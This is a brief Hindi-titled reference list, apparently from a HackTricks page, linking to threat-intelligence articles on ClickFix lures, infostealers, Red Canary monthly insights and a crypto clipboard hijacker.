- [4] [ClickFix फ़ैक्टरी: IUAM ClickFix जनरेटर का पहला खुलासा](https://unit42.paloaltonetworks.com/clickfix-generator-first-of-its-kind/)
- [5] [2025, इन्फोस्टीलर का साल](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [6] [Red Canary – इंटेलिजेंस इनसाइट्स: फ़रवरी 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-february-2026/)
- [7] [Red Canary – इंटेलिजेंस इनसाइट्स: जून 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-june-2026/)
- [8] [Check Point Research – सितारों से अपवोट तक: क्रिप्टो क्लिपबोर्ड हाइजैकर को बढ़ावा देती नकली प्रतिष्ठा](https://research.checkpoint.com/2026/from-stars-to-upvotes-fake-reputation-fueling-a-crypto-clipboard-hijacker/)

{{#include ../../banners/hacktricks-training.md}}
